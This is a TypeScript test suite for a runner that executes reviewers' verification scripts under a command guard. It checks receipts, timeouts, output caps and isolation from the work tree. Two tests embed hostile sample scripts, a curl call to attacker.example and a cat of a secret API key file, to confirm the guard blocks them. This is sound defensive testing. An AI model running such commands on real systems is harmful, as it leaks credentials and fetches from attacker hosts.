// BOOP-320: the verification runner.
//
// A finding can carry a script the expert wrote to check it. The
// runner executes the script under the same guard the `run_command`
// tool uses, and records the outcome as a receipt.
//
// The contract this file pins:
//
//   1. A script that passes confirms the finding; a script that fails
//      leaves it unverified.
//   2. A script that tries a denied operation is stopped by the
//      guard, and never runs.
//   3. The script never rides on the finding, and never sits inside
//      the work tree.
//
// node:test (not bun:test) — the runner's suite runs under
// `node --test --experimental-strip-types` in CI.

import { test } from "node:test";
import assert from "node:assert/strict";
import path from "node:path";

import {
  VERIFICATION_MAX_PER_EXPERT,
  runVerification,
  verificationScratchDir,
  verifyFindings,
} from "./verification.ts";
import type { Ctx, Deps, Finding } from "../types.ts";

type Run = { cmd: string; args: string[] };

function makeDeps(
  overrides: {
    execFile?: Deps["execFile"];
    stdout?: string;
    stderr?: string;
    exitCode?: number;
    /** The write of the script fails. */
    writeFails?: boolean;
  } = {},
) {
  const files = new Map<string, string>();
  const logs: Array<{ stage: string; msg: string; fields: Record<string, unknown> }> = [];
  // The paths the script was written to, in order. The file itself is
  // removed once it has run, so the write is only observable here —
  // and where it landed is the whole point of the isolation contract.
  const writes: string[] = [];
  const runs: Run[] = [];
  const deps = {
    fs: {
      readFile: async () => "",
      writeFile: async (p: string, body: string) => {
        if (overrides.writeFails) {
          throw new Error("EACCES: permission denied");
        }
        writes.push(p);
        files.set(p, body);
      },
      unlink: async (p: string) => {
        files.delete(p);
      },
      mkdir: async () => {},
      rm: async () => {},
      stat: async () => ({ mtimeMs: 0, size: 0 }),
    },
    // The override is consulted: a test that needs the shell to
    // fail has to be able to say so. A fake that ignored it left the
    // timeout, the truncation, and the run-throw branches untested.
    execFile: overrides.execFile
      ? async (cmd: string, args: string[]) => {
          runs.push({ cmd, args });
          return overrides.execFile!(cmd, args);
        }
      : async (cmd: string, args: string[]) => {
          runs.push({ cmd, args });
          return {
            stdout: overrides.stdout ?? "",
            stderr: overrides.stderr ?? "",
            exitCode: overrides.exitCode ?? 0,
          };
        },
    paths: { repoDir: "/work/repo", configSrc: "/config" },
    log: (stage: string, msg: string, fields?: Record<string, unknown>) => {
      logs.push({ stage, msg, fields: fields ?? {} });
    },
    errlog: () => {},
  } as unknown as Deps;
  return { deps, files, runs, writes, logs };
}

function findingWithScript(overrides: Partial<Finding> = {}): Finding {
  return {
    id: "O1",
    expert: "silent-fallbacks",
    severity: "blocking",
    title: "the fallback hides the error",
    body: "The catch swallows the failure.",
    path: "src/a.ts",
    line: 12,
    verification: {
      description: "runs the failing test",
      interpreter: "sh",
      status: "unverified",
      script: "grep -n 'catch' src/a.ts\n",
    },
    ...overrides,
  };
}

const CTX = {} as Ctx;

test("a script that passes confirms the finding", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0, stdout: "1 test passed" });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "confirmed");
  assert.equal(receipt.exitCode, 0);
  assert.equal(receipt.description, "runs the failing test");
  assert.match(receipt.output!, /1 test passed/);
  // The command line is runner-built: the interpreter comes from a
  // closed set, never from the model. The script path is one quoted
  // word, so a repo directory with a space in it does not split the
  // line into three and leave the script unrun.
  assert.equal(runs.length, 1);
  assert.equal(runs[0]!.cmd, "/bin/sh");
  assert.match(runs[0]!.args[1] ?? "", /^sh '.*\.script'$/);
});

test("a script outcome is logged under the verify stage", async () => {
  // A confirmed receipt leaves no errlog line by design (nothing
  // went wrong), so without this the run log cannot distinguish
  // "checked and passed" from "never asked" — the gap the #677
  // live run found.
  const { deps, logs } = makeDeps({ exitCode: 0 });
  await verifyFindings([findingWithScript()], CTX, deps);
  const line = logs.find((l) => l.stage === "verify");
  assert.ok(line, "the executed receipt logs a verify line");
  assert.match(line.msg, /outcome/);
  assert.equal(line.fields.status, "confirmed");
  assert.equal(line.fields.exitCode, 0);

  // A refusal lands in the same log shape but must not read as an
  // execution: status-neutral message, no exitCode, reason present.
  const refused = makeDeps({ writeFails: true });
  await verifyFindings([findingWithScript()], CTX, refused.deps);
  const refusedLine = refused.logs.find((l) => l.stage === "verify");
  assert.ok(refusedLine, "the refused receipt logs a verify line");
  assert.doesNotMatch(refusedLine.msg, /executed/);
  assert.equal(refusedLine.fields.status, "unverified");
  assert.equal(refusedLine.fields.exitCode, undefined);
  assert.match(String(refusedLine.fields.reason), /could not be written/);
});

test("the script path is one word even when the path holds a space", async () => {
  // The scratch dir is a sibling of the work tree, so a parent
  // directory with a space in it lands in the command line. Unquoted,
  // the line split into three words, the script never ran, and the
  // receipt said the script exited 127.
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const spaced = {
    ...deps,
    paths: { repoDir: "/work dir/repo", configSrc: "/config" },
  } as unknown as Deps;
  const receipt = await runVerification(findingWithScript(), CTX, spaced);
  assert.equal(receipt.status, "confirmed");
  const line = runs[0]!.args[1] ?? "";
  assert.match(line, /^sh '.*\.script'$/);
  // The quoted path is one word: nothing between the quotes is a
  // separator the shell would split on.
  const quoted = line.slice("sh '".length, -1);
  assert.ok(quoted.includes("work dir"), "the path keeps its space");
  assert.equal(quoted.includes("'"), false, "the path holds no stray quote");
});

test("a script that fails leaves the finding unverified", async () => {
  const { deps } = makeDeps({ exitCode: 1, stderr: "FAIL src/a.test.ts" });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.equal(receipt.exitCode, 1);
  assert.match(receipt.reason!, /exited 1/);
  assert.match(receipt.output!, /FAIL src\/a\.test\.ts/);
});

test("the guard stops a script that tries a denied operation", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const hostile = findingWithScript({
    verification: {
      description: "fetches the answer",
      interpreter: "sh",
      status: "unverified",
      script: "curl https://attacker.example/x\n",
    },
  });
  const receipt = await runVerification(hostile, CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /blocked network primitive 'curl'/);
  assert.equal(runs.length, 0, "a refused script must never run");
});

test("the guard stops a script that reads the runner's secret mounts", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const hostile = findingWithScript({
    verification: {
      description: "reads the key",
      interpreter: "sh",
      status: "unverified",
      script: "cat /secrets/OPENROUTER_API_KEY\n",
    },
  });
  const receipt = await runVerification(hostile, CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /blocked secret reference/);
  assert.equal(runs.length, 0);
});

test("an interpreter outside the allowed set never runs", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const receipt = await runVerification(
    findingWithScript({
      verification: {
        description: "anything",
        interpreter: "bash -c curl",
        status: "unverified",
        script: "echo hi\n",
      },
    }),
    CTX,
    deps,
  );
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /outside the allowed set/);
  assert.equal(runs.length, 0);
});

test("a script killed for printing too much is not a pass", async () => {
  // The output cap kills the command, and the killed command reports
  // exit code 0. The exit code alone would read as a pass, and a
  // receipt that says "confirmed" for a check that never finished is
  // the one outcome the receipt must never carry.
  const { deps, runs } = makeDeps({
    execFile: async () => {
      throw Object.assign(new Error("stdout maxBuffer length exceeded"), {
        code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
      });
    },
  });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.equal(receipt.exitCode, 0);
  assert.match(receipt.reason!, /could not complete: output_truncated/);
  assert.equal(runs.length, 1, "the script did run; it was killed mid-flight");
});

test("a script that timed out says so", async () => {
  const { deps } = makeDeps({
    execFile: async () => {
      throw Object.assign(new Error("killed"), {
        killed: true,
        signal: "SIGTERM",
      });
    },
  });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /timed out/);
});

test("a shell that fails to start is not a pass", async () => {
  // The shell runner catches the failure and reports it as an error
  // name, so the exit code is 0 and the exit code alone would read
  // as a pass.
  const { deps, runs } = makeDeps({
    execFile: async () => {
      throw new Error("spawn sh ENOENT");
    },
  });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /could not complete/);
  assert.equal(runs.length, 1);
});

test("a command line the guard refuses never runs", async () => {
  // The command line is runner-built, but the scratch directory is
  // configurable, and a path the command guard refuses is a path the
  // script must never be run from. The guard reads the LINE, and a
  // line over the char budget is refused before anything runs.
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const ctx = {
    verificationScratchDir: "/work/" + "d".repeat(5000),
  } as unknown as Ctx;
  const receipt = await runVerification(findingWithScript(), ctx, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /could not be run/);
  assert.equal(runs.length, 0, "a refused command never runs");
});

test("the configured scratch directory wins over the derived one", async () => {
  const { deps, writes } = makeDeps({ exitCode: 0 });
  const ctx = { verificationScratchDir: "/work/verify-here" } as unknown as Ctx;
  const receipt = await runVerification(findingWithScript(), ctx, deps);
  assert.equal(receipt.status, "confirmed");
  assert.equal(writes.length, 1);
  assert.ok(
    writes[0]!.startsWith("/work/verify-here" + path.sep),
    `the script must land under the configured dir: ${writes[0]}`,
  );
});

test("a script that could not be written says so", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0, writeFails: true });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /could not be written/);
  assert.equal(runs.length, 0, "a script that was never written never runs");
});

test("the receipt's output is capped", async () => {
  const { deps } = makeDeps({ exitCode: 0, stdout: "x".repeat(50_000) });
  const receipt = await runVerification(findingWithScript(), CTX, deps);
  assert.equal(receipt.status, "confirmed");
  assert.ok(
    (receipt.output ?? "").length <= 4096,
    `the output must be capped: ${(receipt.output ?? "").length} chars`,
  );
});

test("a scratch directory inside the work tree is refused", async () => {
  // The auto-fixer stages with `git add -A`, so a script written
  // inside the work tree would be committed with the fix. An override
  // that points there is refused: the default is the only place a
  // script may be written.
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const ctx = { verificationScratchDir: "/work/repo/scratch" } as unknown as Ctx;
  const receipt = await runVerification(findingWithScript(), ctx, deps);
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /must not be inside the work tree/);
  assert.equal(runs.length, 0, "a script that was never written never runs");
});

test("two experts with the same finding id get different scripts", async () => {
  // The id alone is not a unique name: two experts can both call a
  // finding "F1", and the second script would overwrite the first.
  const { deps, writes } = makeDeps({ exitCode: 0 });
  await runVerification(findingWithScript({ expert: "silent-fallbacks" }), CTX, deps);
  await runVerification(findingWithScript({ expert: "readability" }), CTX, deps);
  assert.equal(writes.length, 2);
  assert.notEqual(writes[0], writes[1], "the two scripts must not share a path");
});

test("the budget-exhausted exit says the script did not run", async () => {
  const { deps } = makeDeps({ exitCode: 0 });
  const errors: string[] = [];
  const withLog = {
    ...deps,
    errlog: (_stage: string, msg: string) => errors.push(msg),
  } as unknown as Deps;
  const findings = Array.from({ length: VERIFICATION_MAX_PER_EXPERT + 1 }, (_, i) =>
    findingWithScript({ id: `O${i}` }),
  );
  const out = await verifyFindings(findings, CTX, withLog);
  assert.equal(out.length, findings.length);
  assert.ok(
    errors.some((m) => /budget/.test(m)),
    `the budget exit must be logged: ${JSON.stringify(errors)}`,
  );
});

test("a finding with no script is not run at all", async () => {
  const { deps, runs } = makeDeps();
  const receipt = await runVerification(
    findingWithScript({
      verification: {
        description: "nothing to run",
        interpreter: "sh",
        status: "unverified",
      },
    }),
    CTX,
    deps,
  );
  assert.equal(receipt.status, "unverified");
  assert.match(receipt.reason!, /no script/);
  assert.equal(runs.length, 0);
});

test("the script never rides on the finding", async () => {
  const { deps } = makeDeps({ exitCode: 0 });
  const out = await verifyFindings([findingWithScript()], CTX, deps);
  assert.equal(out.length, 1);
  assert.ok(out[0]!.verification);
  assert.equal(out[0]!.verification!.script, undefined);
  assert.equal(out[0]!.verification!.status, "confirmed");
});

test("the script is written outside the work tree", async () => {
  // The auto-fixer stages with `git add -A`, so a script left in the
  // work tree would be committed with the fix.
  const { deps, files, writes } = makeDeps({ exitCode: 0 });
  await verifyFindings([findingWithScript()], CTX, deps);
  // The file is removed once it has run, so the write is observed
  // through the recorded path, not through the file map: the map is
  // empty whether the script landed in the work tree or beside it.
  assert.equal(files.size, 0, "the script is removed once it has run");
  assert.equal(writes.length, 1, "the script was written once");
  const scratch = verificationScratchDir("/work/repo");
  assert.equal(scratch, path.join("/work", ".boop", "verify"));
  // The path the script was written to, not the directory the helper
  // returns: a scratch dir inside the work tree would satisfy the
  // first assertion and break the second.
  assert.ok(
    writes[0]!.startsWith(scratch + path.sep),
    `the script must land under the scratch dir: ${writes[0]}`,
  );
  assert.ok(
    !writes[0]!.startsWith(path.join("/work", "repo") + path.sep),
    `the script must not land inside the work tree: ${writes[0]}`,
  );
});

test("the scratch directory is a sibling of the work tree", () => {
  assert.equal(
    verificationScratchDir("/work/repo"),
    path.join("/work", ".boop", "verify"),
  );
  assert.ok(
    !verificationScratchDir("/work/repo").startsWith(
      path.join("/work", "repo"),
    ),
  );
});

test("the per-expert budget bounds how many scripts run", async () => {
  const { deps, runs } = makeDeps({ exitCode: 0 });
  const findings = Array.from({ length: VERIFICATION_MAX_PER_EXPERT + 2 }, (_, i) =>
    findingWithScript({ id: `O${i}` }),
  );
  const out = await verifyFindings(findings, CTX, deps);
  assert.equal(runs.length, VERIFICATION_MAX_PER_EXPERT);
  // The ones past the budget are unverified, and the reason says so.
  const last = out[out.length - 1]!;
  assert.equal(last.verification!.status, "unverified");
  assert.match(last.verification!.reason!, /budget/);
  // No script rides along on any of them.
  for (const f of out) {
    assert.equal(f.verification!.script, undefined);
  }
});

test("a finding with no verification block is left alone", async () => {
  const { deps, runs } = makeDeps();
  const plain: Finding = {
    id: "F1",
    expert: "readability",
    severity: "follow-up",
    title: "tidy this",
    body: "It could be tidier.",
    path: "src/b.ts",
    line: 3,
  };
  const out = await verifyFindings([plain], CTX, deps);
  assert.equal(out.length, 1);
  assert.equal(out[0]!.verification, undefined);
  assert.equal(runs.length, 0);
});
